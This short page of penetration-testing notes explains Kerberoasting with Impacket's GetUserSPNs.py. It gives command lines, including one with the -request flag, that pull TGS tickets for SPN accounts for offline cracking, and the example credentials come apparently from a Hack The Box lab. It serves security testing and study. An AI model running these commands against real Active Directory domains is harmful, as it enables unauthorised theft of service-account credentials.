---
icon: ticket
description: Kerberoasting with Impacket GetUserSPNs.py to request and crack TGS tickets for SPN accounts.
layout:
  description:
    visible: false
---

# GetUserSPNs - Tool

### **GetUserSPNs.py**

> This tool is part of the **Impacket** suite, used for security testing and Active Directory audits. It exploits the **Kerberoasting** vulnerability, which allows extracting service tickets (TGS) for accounts configured with SPNs (Service Principal Names).

Example:

```bash
GetUserSPNs.py domain.local/username:password
```

This command recovers a Ticket Granting Service (TGS) ticket for offline cracking.

```bash
GetUserSPNs.py active.htb/SVC_TGS:GPPstillStandingStrong2k18
```

Add the `-request` parameter:/
This option downloads TGS tickets directly for offline cracking.

```bash
GetUserSPNs.py active.htb/SVC_TGS:GPPstillStandingStrong2k18 -request
```

<figure><img src="../../.gitbook/assets/image (2101).png" alt=""><figcaption></figcaption></figure>
